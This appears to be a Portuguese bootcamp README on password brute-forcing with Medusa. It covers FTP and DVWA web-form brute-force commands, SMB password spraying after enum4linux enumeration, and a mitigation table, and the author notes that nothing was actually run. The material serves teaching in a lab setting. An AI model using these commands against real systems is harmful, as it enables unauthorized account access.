# Ataque de Força Bruta de Senhas com Medusa e Kali Linux

Projeto do Bootcamp Santander - Cibersegurança do Zero à Prática, da
[DIO](https://www.dio.me/). Ambiente proposto: Kali Linux + Metasploitable2
(FTP, SMB) + DVWA, em rede host-only.

**Status:** não consegui rodar os ataques num ambiente real montado nesta
máquina. Abaixo estão as wordlists e os comandos utilizados, com a sintaxe
estudada na documentação oficial do Medusa.

## Wordlists

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt)
- [`wordlists/senhas.txt`](wordlists/senhas.txt)

## Comandos utilizados

### Força bruta em FTP

```bash
medusa -h <IP_ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t4 -f
```

### Automação em formulário web (DVWA)

```bash
medusa -h <IP_ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -t4 -f
```

### Password spraying em SMB com enumeração de usuários

```bash
enum4linux -U <IP_ALVO>

medusa -h <IP_ALVO> -U usuarios_smb.txt -p "123456" -M smbnt -t4
```

Comandos comentados em [`scripts/comandos-medusa.sh`](scripts/comandos-medusa.sh).

## Validação de acessos

Não validada — os comandos não foram executados contra um ambiente real
nesta entrega, por não ter sido possível montar/rodar o laboratório
(Kali + Metasploitable2/DVWA) nesta máquina a tempo.

## Recomendações de mitigação

| Ataque | Mitigação |
|---|---|
| Força bruta em FTP | Desativar FTP anônimo; preferir SFTP/FTPS; bloqueio de IP após N falhas (ex: fail2ban) |
| Automação em formulário web | CAPTCHA, rate-limiting, token CSRF, MFA |
| Password spraying em SMB | Política de senha forte, MFA, monitoramento de tentativas distribuídas, desativar SMBv1 |
